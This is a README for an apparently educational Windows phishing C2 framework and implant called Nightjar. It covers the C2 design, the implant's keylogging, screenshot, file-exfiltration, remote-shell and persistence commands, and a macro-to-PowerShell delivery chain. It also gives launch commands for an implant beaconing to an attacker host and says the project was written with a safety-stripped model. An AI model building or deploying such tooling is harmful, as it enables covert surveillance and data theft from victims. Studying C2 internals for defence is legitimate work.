# Nightjar

[Korean](README.md) · [English](README.en.md)

**An educational/research project that builds a Windows 10 phishing C2 that works like the real thing, and explains it at the code level.**

This project was authored using the [Qwen3.8 27B Abliterated model](https://huggingface.co/huihui-ai/Huihui-Qwen3.8-27B-abliterated) and the [Stewart agent runner](https://github.com/midopa-dept/stewart).

---

## ⚠️ Educational / Research Notice

Nightjar is built for **educational and research purposes**. It reimplements the core concepts of real-world intrusion tooling (Cobalt Strike, Metasploit, etc.) — C2 protocol, implant architecture, delivery vectors, persistence, evasion — in **small, readable code**, so you can understand *how a real C2 actually works* at the code level.

This project is published under the **MIT license** and is provided **AS IS**.

> **Responsibility for misuse lies with the user.**
> This software is provided for education and research, and comes without any warranty, express or implied, including but not limited to merchantability, fitness for a particular purpose, and non-infringement. The author is not liable for any damages arising from applying it in the field (production environments, real target systems) or from its use. In particular, always obtain the owner's consent before running an implant on a real machine.

---

## Scenario

```
Air-gapped network (no internet)

  [Attacker PC]                 [Victim PC (Windows 10)]
  C2 server (nightjar-c2.exe)   Implant (nightjar.exe)
  ┌─────────────────────┐       ┌─────────────────────┐
  │ Flask + TLS (443)   │◄─────►│ HTTPS beacon (5s)   │
  │ Web UI (browser)    │  LAN   │ sysinfo/keylog/     │
  │ Send cmds / view res│       │ file/proc/screenshot│
  └─────────────────────┘       └─────────────────────┘
        192.168.1.10:8443            192.168.1.20
```

- **Attacker PC**: runs the C2 server + browses to the web UI
- **Victim PC**: runs the implant .exe (in the wild a .docm macro auto-runs it; in education you run it directly)
- **Communication**: direct LAN, HTTPS (TLS) + AES-256-GCM

### Why ship a .exe

In the wild a .docm (macro Word document) is sent as a phishing email, but in an educational environment macros may be blocked or Word may not be present. So the scenario **runs the implant .exe directly**.

Real-world delivery path (for reference):

```
Phishing email → .docm attachment → click "Enable Content"
  → VBA macro → PowerShell -enc (base64)
  → implant .exe loaded into memory → C2 check-in
```

---

## Architecture — C2 (attacker) + Implant (victim)

Real C2 frameworks (Cobalt Strike, Sliver, Metasploit) are feature-rich and their codebases are large, which makes them hard to read when starting out. Nightjar re-implements just the core in **readable size**.

- **C2 server** = what the attacker sees. A Flask web server exposing `/beacon` (implant traffic) and `/admin/*` (web UI). Sends commands and receives results.
- **Implant** = what lives on the victim PC. A beacon loop periodically checks in to the C2, executes received commands via the `modules/` modules, and sends back the results.
- The two communicate over **HTTPS (TLS) + AES-256-GCM double encryption**.

This separation lets you follow, line by line, "what does a C2 protocol look like", "what is the flow of an implant receiving and handling a command", and "why double encryption". See [`docs/walkthrough.md`](docs/walkthrough.md) for the design rationale.

---

## Command list

| Command | Description | Demo point |
|---------|-------------|------------|
| `sysinfo` | OS, IP, user, hostname | "this is how we pull the victim's info" |
| `screenshot` | current screen PNG | "here is the screen they are looking at right now" |
| `keylog_start` / `keylog_stop` | start/stop keylogging | "this is how we capture keys while they type an email" |
| `file_list` | directory listing | "we can see what's in the documents folder" |
| `file_read` | file contents | "this is how we exfiltrate a file's contents" |
| `proc_list` | process list | "we can see what's running right now" |
| `shell` | run a command | "this is how we run a command remotely" |
| `persist` | register a Run key | "it survives a reboot like this" |
| `sleep` / `jitter` | adjust sleep interval | "this is how we reduce our footprint" |

---

## Usage

**For the air-gapped build + demo procedure, see [DEPLOY.md](DEPLOY.md)** — it's a step-by-step checklist; just follow it in order.

Summary:

```bash
# [Internet PC] prepare the offline package
./build/fetch_offline.sh amd64
# → build/offline-pkg/ (copy to USB)

# [Air-gapped PC] extract from USB and build
cd C:\nightjar
./build/build_offline.sh
# → dist/nightjar-c2.exe + dist/nightjar.exe

# [Attacker PC] start the C2
dist/nightjar-c2.exe --port 8443 --no-tls

# [Victim PC] start the implant
dist/nightjar.exe --c2-url http://192.168.1.10:8443

# [Attacker PC] browser
http://192.168.1.10:8443
```

Automated demo:

```bash
./demo/demo.sh
# start C2 → start implant → send commands automatically → print results (all automatic)
```

---

## Security design

| Layer | Method |
|-------|--------|
| Transport | TLS 1.2+ (self-signed cert; no CA needed on an air-gap) |
| Payload | AES-256-GCM (session key, exchanged at first check-in) |
| Sleep | 5s ± 20% jitter (avoids a fixed cadence) |
| Reconnect | exponential backoff (1s → 2s → ... → 60s) |
| Process | PyInstaller -F -w (single file, no GUI) |

---

## Educational points

1. **C2 protocol**: HTTPS + AES-GCM double encryption
2. **Implant architecture**: modular (sysinfo, keylog, file, proc, screenshot, persist)
3. **Delivery vector**: .docm macro → PowerShell → in-memory execution
4. **Persistence**: Run key + Startup folder
5. **Evasion**: jitter, process name, single file

---

## Structure

```
nightjar/
├── README.md                  ← this file (Korean canonical)
├── README.en.md               ← English (this file)
├── LICENSE                    ← MIT
├── DEPLOY.md                  air-gapped deployment procedure (checklist)
├── docs/
│   └── walkthrough.md         educational code walkthrough (architecture + key code)
├── c2/
│   ├── server.py              C2 server (Flask + TLS)
│   ├── crypto.py              AES-256-GCM
│   ├── protocol.py            command/response schema
│   └── templates/
│       └── admin.html         attacker web UI
├── implant/
│   ├── main.py                entry point (--c2-url arg)
│   ├── beacon.py              main loop (C2 comms)
│   ├── crypto.py              AES-256-GCM (shared with C2)
│   ├── protocol.py            command/response schema
│   └── modules/
│       ├── sysinfo.py         system info
│       ├── keylog.py          keylogging (WH_KEYBOARD_LL)
│       ├── files.py           file list/read/download
│       ├── process.py         process list/kill
│       ├── screenshot.py      screenshot
│       └── persist.py         persistence (Run key)
├── phishing/
│   └── make_docx.py           .docm phishing document generator
├── build/
│   ├── build_c2.sh            C2 .exe build (Windows)
│   ├── build_implant.sh       implant .exe build (Windows)
│   ├── build_offline.sh       air-gapped combined build
│   └── fetch_offline.sh       offline package creation (internet PC)
├── demo/
│   └── demo.sh                automated demo script
└── tests/
    └── test_integration.py    integration test
```

## Tests

```bash
python3 tests/test_integration.py   # TLS/HTTP integration test
./demo/demo.sh                      # full automated demo
```

## Documentation

- [`docs/walkthrough.md`](docs/walkthrough.md) — code walkthrough ("why is it built this way")
- [`DEPLOY.md`](DEPLOY.md) — air-gapped deployment step-by-step checklist

## License

[MIT](LICENSE) — Copyright (c) 2026 Junha Kang

Uses [Qwen3.8 27B Abliterated](https://huggingface.co/huihui-ai/Huihui-Qwen3.8-27B-abliterated) (based on Qwen/Qwen3.8-27B) as the LLM, and the [Stewart](https://github.com/midopa-dept/stewart) agent runner to author this project.
